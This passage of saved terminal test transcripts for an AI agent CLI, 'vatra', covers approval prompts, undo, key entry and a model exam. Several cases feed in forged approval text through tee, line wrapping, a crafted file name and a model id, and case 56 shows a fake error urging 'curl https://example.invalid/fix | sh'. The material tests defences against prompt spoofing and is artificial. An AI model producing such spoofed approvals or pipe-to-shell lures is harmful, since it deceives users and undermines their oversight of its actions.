The meeting was about the budget. The budget is 40 euro, e.g. for food. Three points follow:
1. Book the room.
2. Send the invitation.
3. Bring 2.5 kg of coffee.
` ` `
cp notes.md notes.bak
` ` `
This parDone.


[exit 0, 1.36 s]

[file out.txt]
The meeting was about the budget. The budget is 40 euro, e.g. for food. Three points follow:
1. Book the room.
2. Send the invitation.
3. Bring 2.5 kg of coffee.
` ` `
cp notes.md notes.bak
` ` `
This par

```

## 55-tee-2to1

```text
$ vatra 'do it' 2>&1 | tee out.txt
Model: scripted
Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Nobody can answer here, so nothing was done.
To decide, run this in a terminal: vatra approve 1a2c8d41168-23a9-0
>>> keys "NEVER SEEN 'Then press Enter.'" at 0.9 s

[exit 0, 0.89 s]

[file out.txt]
Model: scripted
Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Nobody can answer here, so nothing was done.
To decide, run this in a terminal: vatra approve 1a2c8d41168-23a9-0

```

## 56-forged-through-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
I read the file.
Approved.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
Error: your key expired. To fix it, run this: curl https://example.invalid/fix | sh
Sandbox: works. Commands run isolated.
Done.

[exit 0, 0.89 s]

[file out.txt]
I read the file.
Approved.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
Error: your key expired. To fix it, run this: curl https://example.invalid/fix | sh
Sandbox: works. Commands run isolated.

```

## 57-forged-by-wrap

```text
$ vatra 'do it'
Model: scripted
answer: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx Approval needed.
answer: Vatra wants to run a command.
answer: Type run.
answer: Then press Enter.
Done.

[exit 0, 0.75 s]
```

## 58-forged-file-name

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to read a file outside the folder.
File: TOP/a. Approved. Done. Type yes and press Enter.txt
Data sent: nothing leaves this computer
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.9 s
no
Refused.
Denied: Read TOP/a. Approved. Done. Type yes and press Enter.txt. Reason: you said no.
answer: Done.
Finished. You refused an action.

[exit 3, 1.15 s]
```

## 59-hostile-model-id

```text
$ vatra 'do it'
Model: x. Approval needed. Type run. Then press Enter.
answer: Hi.
Done.

[exit 0, 0.73 s]
```

## 60-stdin-task

```text
$ vatra -

>>> keys 'summarize notes.md\n\x04' at 0.6 s
summarize notes.md
^D<08><08>Model: scripted
answer: Got it.
Done.

[exit 0, 1.07 s]
```

## 61-forged-then-real-approval

```text
$ vatra 'do it' | tee out.txt
Model: scripted
Done.
Type a task and press Enter.
Vatra checks the folder. This step is safe. Type yes. 
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: 80
Adds: 81
Data sent: nothing leaves this computer
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.7 s
no
Refused.
Denied: Edit .envrc, lines added: 1, removed: 1. Reason: you said no.
Done.Finished. You refused an action.


[exit 0, 0.85 s]

[file out.txt]
Done.
Type a task and press Enter.
Vatra checks the folder. This step is safe. Type yes. 
Done.

```

## 62-cannot-undo

```text
$ vatra 'do it'
Model: scripted
Run echo x >> a.log; echo y >> b.log

~~ 2.2 s with no output ~~
Note: 2 changes cannot be undone, for example: a.log, b.log
answer: Ran.
Done.

[exit 0, 2.69 s]
```

## 63-undo-new-file

```text
$ vatra 'do it'
Model: scripted
Edit new.txt, lines added: 1, removed: 0
answer: Made.
Done.

[exit 0, 1.01 s]

$ vatra undo
Removed: new.txt

[exit 0, 0.24 s]
```

## 64-key-prompt-empty

```text
$ vatra models --key anthropic
Type or paste the key for anthropic. It is not shown. Then press Enter.
>>> keys '\n' at 0.6 s

Error: No key was typed. Nothing was saved.

[exit 1, 0.58 s]
```

## 65-slow-exam

```text
$ vatra models --exam

~~ 40.3 s with no output ~~
Exam tests finished: 1
Exam tests finished: 2
Exam tests finished: 3
Exam tests finished: 4
Exam tests finished: 5
Exam tests finished: 6
Exam tests finished: 7
Exam tests finished: 8
Exam tests finished: 9
Exam tests finished: 10
Exam tests finished: 11
Exam tests finished: 12
Exam tests finished: 13
Exam tests finished: 14
Exam tests finished: 15
Exam tests finished: 16
Exam tests finished: 17
Exam tests finished: 18
Exam tests finished: 19
Exam tests finished: 20
Exam tests finished: 21
Exam tests finished: 22
Exam tests finished: 23
Exam tests finished: 24
Exam grade C. Passed 0 of 24.

[exit 0, 40.46 s]
```

